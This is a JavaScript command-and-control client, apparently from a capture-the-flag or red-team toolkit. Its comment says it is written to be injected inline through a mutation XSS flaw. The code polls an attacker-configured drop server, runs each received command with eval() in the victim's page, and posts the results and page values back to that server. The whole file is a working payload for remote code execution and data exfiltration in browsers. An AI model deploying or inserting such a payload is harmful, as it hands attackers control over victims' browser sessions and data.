// C2 client (no single quotes, no ampersands - safe for inline mXSS attribute embedding).
(function () {
  var CFG = window.__C2CFG__ || {};
  var dropBase = CFG.dropBase || "";
  var cmdToken = CFG.cmdToken;
  var pollMs = CFG.pollMs || 800;
  function resToken() { var el = document.getElementById("team"); return el ? el.value : CFG.resToken; }
  function sleep(ms) { return new Promise(function (r) { setTimeout(r, ms); }); }
  function drop(tok, body, method) {
    var opt = method === "POST" ? { method: "POST", body: body == null ? "" : body } : { cache: "no-store" };
    return fetch(dropBase + "/drop?t=" + encodeURIComponent(tok), opt).then(function (r) { return r.text(); });
  }
  var helpers = {
    sleep: sleep,
    drop: drop,
    resToken: resToken,
    cmdToken: cmdToken,
    popups: [],
    openPopup: function () {
      var w = window.open("about:blank", "_blank", "width=320,height=240");
      if (w) helpers.popups.push(w);
      return w;
    },
    log: function (obj) { return drop(resToken(), JSON.stringify(obj), "POST"); }
  };
  window.__C2__ = helpers;
  var last = null;
  function handle(txt) {
    if (!txt) { return; }
    if (txt.indexOf("CMD:") !== 0) { return; }
    if (txt === last) { return; }
    last = txt;
    var id = null;
    var cmd = null;
    try { cmd = JSON.parse(txt.slice(4)); id = cmd.id; } catch (e) {}
    if (!cmd) { return; }
    Promise.resolve().then(function () { return eval(cmd.code); }).then(function (val) {
      return drop(resToken(), JSON.stringify({ id: id, ok: true, val: val }), "POST");
    }).catch(function (e) {
      return drop(resToken(), JSON.stringify({ id: id, ok: false, err: String(e) }), "POST");
    });
  }
  function poll() {
    drop(cmdToken, null, "GET").then(handle).catch(function (e) {}).then(function () { setTimeout(poll, pollMs); });
  }
  poll();
})();
